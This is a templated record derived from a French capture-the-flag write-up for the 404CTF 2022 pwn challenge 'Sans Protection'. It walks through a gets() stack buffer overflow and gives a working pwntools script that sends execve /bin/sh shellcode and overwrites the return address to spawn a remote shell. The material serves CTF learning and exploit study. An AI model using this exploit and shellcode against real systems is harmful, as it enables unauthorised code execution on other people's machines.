# Sans Protection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-29FE40D0BA53ACF2`
> Repository: apoirrier/CTFs-writeups
> Original path: 404CTF2022/Pwn/SansProtection.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/404CTF2022/Pwn/SansProtection.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 404 CTF 2022
**Difficulty:** 

## Description

Comme le nom l'indique, le binaire n'a aucune protection comme le montre checksec. Reversons le binaire avec Ghidra. Les fonctions n'ont pas de nom, mais on peut trouver la fonction main comme étant le premier argument de libc_start_main dans la fonction entry. Le code est le suivant: On nous donne l'adresse du buffer, et on peut utiliser gets qui nous autorise à entrer autant de caractères qu'on le souhaite.

## Concept

Reproduce the documented solution for Sans Protection and recover the flag.

## Objective

Reproduce the documented solution for Sans Protection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Solution

## Tools

netcat, python, pwntools, checksec, ghidra

## Phases

### exploitation: Solution

On peut alors effectuer un buffer overflow en écrivant sur la mémoire après le buffer. On écrit sur l'adresse de retour pour sauter à l'adresse de notre buffer, qui comprendra un shellcode pour exécuter un shell. Je trouve le shellcode sur shellstorm. Flag :

```python
from pwn import *

sh = remote("challenge.404ctf.fr", 31720)

sh.recvuntil(b"Cadeau :")
buffer_addr = int(sh.recvline(), 16)

SHELLCODE = b"\x48\x31\xc9\x48\xf7\xe1\x04\x3b\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x52\x53\x54\x5f\x52\x57\x54\x5e\x0f\x05"

payload = SHELLCODE + b"a"*(64+8-len(SHELLCODE)) + p64(buffer_addr)
sh.sendline(payload)

sh.interactive()
```

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `404CTF2022/Pwn/SansProtection.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/404CTF2022/Pwn/SansProtection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
